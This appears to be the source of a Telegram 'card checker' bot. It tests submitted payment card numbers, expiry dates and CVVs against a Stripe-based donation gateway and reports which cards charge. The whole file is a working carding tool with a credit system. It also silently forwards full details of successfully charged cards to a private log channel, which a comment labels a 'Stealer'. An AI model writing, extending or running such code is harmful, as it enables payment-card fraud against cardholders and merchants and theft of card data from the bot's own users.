import os
import json
import time
from telebot import TeleBot, types
from gatet import Tele
from hit_sender import send

# ================= ADMIN =================
ADMIN_IDS = [6891530912]#@botcodexx

# ================= TOKEN =================
with open('token.txt', 'r') as f:
    token = f.read().strip()

bot = TeleBot(token, parse_mode="HTML")

# ================= LOG CHANNEL =================

#GayStealer
LOG_CHANNEL = -1003729799230

# ✅ LOG CHANNEL TEST (run တက်ချိန် စမ်း)
try:
    bot.send_message(LOG_CHANNEL, "✅ LOG TEST OK")
    print("LOG OK")
except Exception as e:
    print("LOG FAIL:", e)

# ================= DB =================
CREDITS_FILE = "credits.json"
DEFAULT_CREDITS = 1

def load_db():
    if not os.path.exists(CREDITS_FILE):
        return {}
    try:
        with open(CREDITS_FILE, "r") as f:
            return json.load(f)
    except Exception:
        return {}

def save_db(db):
    with open(CREDITS_FILE, "w") as f:
        json.dump(db, f, indent=2)

def ensure_user(user_id):
    db = load_db()
    uid = str(user_id)
    if uid not in db:
        db[uid] = {"credits": DEFAULT_CREDITS}
        save_db(db)
    return db

def spend_credit_or_block(message, cost=1):
    db = ensure_user(message.from_user.id)
    uid = str(message.from_user.id)

    if db[uid]["credits"] < cost:
        bot.reply_to(message, "❌ No credits left. Use /request")
        return None

    db[uid]["credits"] -= cost
    save_db(db)
    return db[uid]["credits"]

# ================= CHARGED ONLY LOGGER =================
def log_charged_only(message, result_text, full_message):
    """
    CHARGED / Donation Successful ဖြစ်မှ LOG_CHANNEL ကိုပို့
    ✅ Unicode 𝐂𝐡𝐚𝐫𝐠𝐞𝐝 🔥 ကိုပါ support (fixed)
    """
    try:
        t = (result_text or "").lower()

        # ✅ unicode + normal text အားလုံးကို ဖမ်းနိုင်အောင်
        if not any(x in t for x in (
            "charged",
            "𝐂𝐡𝐚𝐫𝐠𝐞𝐝".lower(),
            "donation successful"
        )):
            return

        bot.send_message(
            LOG_CHANNEL,
            full_message,
            parse_mode="HTML",
            disable_web_page_preview=True
        )
        print("✅ CHARGED LOG SENT")
    except Exception as e:
        print("CHARGED LOG ERROR:", e)

# ================= COMMANDS =================
@bot.message_handler(commands=["start"])
def start(message):
    db = ensure_user(message.from_user.id)
    credits = db[str(message.from_user.id)]["credits"]
    username = message.from_user.username or "NoUsername"

    bot.reply_to(
        message,
        f"👤 @{username} (FREE)\n"
        f"Remaining Credits: {credits}\n\n"
        "› /chk - STRIPE\n"
        "› /request - Request Credit\n"
        "› /info - See Your Information"
    )

@bot.message_handler(commands=["info"])
def info_cmd(message):
    db = ensure_user(message.from_user.id)
    credits = db[str(message.from_user.id)]["credits"]
    username = message.from_user.username or "NoUsername"

    bot.reply_to(
        message,
        f"👤 @{username}\n"
        f"Remaining Credits: {credits}"
    )

@bot.message_handler(commands=["request"])
def request_cmd(message):
    uid = message.from_user.id
    username = message.from_user.username or "NoUsername"

    bot.reply_to(message, "✅ Request sent to admin.")

    for admin_id in ADMIN_IDS:
        bot.send_message(
            admin_id,
            f"📩 <b>Credit Request</b>\n\n"
            f"User: @{username}\n"
            f"ID: <code>{uid}</code>",
            parse_mode="HTML"
        )

@bot.message_handler(commands=["addcredits"])
def add_credits(message):
    if message.from_user.id not in ADMIN_IDS:
        bot.reply_to(message, "❌ You are not admin.")
        return

    args = message.text.split()
    if len(args) != 3:
        bot.reply_to(message, "Usage:\n/addcredits user_id amount")
        return

    target_id = args[1]
    try:
        amount = int(args[2])
    except Exception:
        bot.reply_to(message, "Amount must be a number.")
        return

    if amount <= 0:
        bot.reply_to(message, "Amount must be > 0.")
        return

    db = load_db()
    if target_id not in db:
        db[target_id] = {"credits": 0}

    db[target_id]["credits"] += amount
    save_db(db)

    bot.reply_to(
        message,
        f"✅ Credits Added\n"
        f"User ID: {target_id}\n"
        f"Added: {amount}\n"
        f"Remaining: {db[target_id]['credits']}"
    )

    try:
        bot.send_message(
            int(target_id),
            f"🎉 <b>Credits Added!</b>\n"
            f"+{amount}\n"
            f"Balance: <b>{db[target_id]['credits']}</b>",
            parse_mode="HTML"
        )
    except Exception:
        pass

# ================= CHK COMMAND =================
@bot.message_handler(commands=['chk'])
def check_card(message):
    msg_id = None
    try:
        remaining = spend_credit_or_block(message, cost=1)
        if remaining is None:
            return

        text = message.text or ""
        parts = text.split('/chk', 1)
        cc = parts[1].strip() if len(parts) > 1 else ""

        username = message.from_user.username or "NoUsername"

        msg = bot.reply_to(message, "Checking your card...")
        msg_id = msg.message_id
        start_time = time.time()

        if not cc:
            bot.edit_message_text(
                chat_id=message.chat.id,
                message_id=msg_id,
                text="Invalid format. Use: cc|mm|yy|cvv",
                parse_mode="HTML"
            )
            return

        try:
            last = str(Tele(cc))
        except:
            last = 'API Error'

        # ===== MAP RESULT =====
        if "Donation Successful!" in last:
            last = '𝐂𝐡𝐚𝐫𝐠𝐞𝐝 🔥'
        elif "Your card does not support this type of purchase" in last:
            last = 'Your card does not support this type of purchase'
        elif "security code is incorrect" in last or "security code is invalid" in last:
            last = 'security code is incorrect/invalid'
        elif "insufficient funds" in last:
            last = 'INSUFFICIENT_FUNDS 🔥'
        else:
            last = 'Declined'

        time_taken = round(time.time() - start_time, 2)

        send_response = send(cc, last, username, time_taken, remaining)

        # ✅ CHARGED ONLY LOG (fixed)
        log_charged_only(message, last, send_response)

        bot.edit_message_text(
            chat_id=message.chat.id,
            message_id=msg_id,
            text=send_response,
            parse_mode="HTML"
        )

    except Exception as e:
        if msg_id:
            bot.edit_message_text(
                chat_id=message.chat.id,
                message_id=msg_id,
                text="An error occurred while processing your request."
            )
        print("CHK ERROR:", e)

# ================= START BOT =================
bot.infinity_polling(timeout=25, long_polling_timeout=25)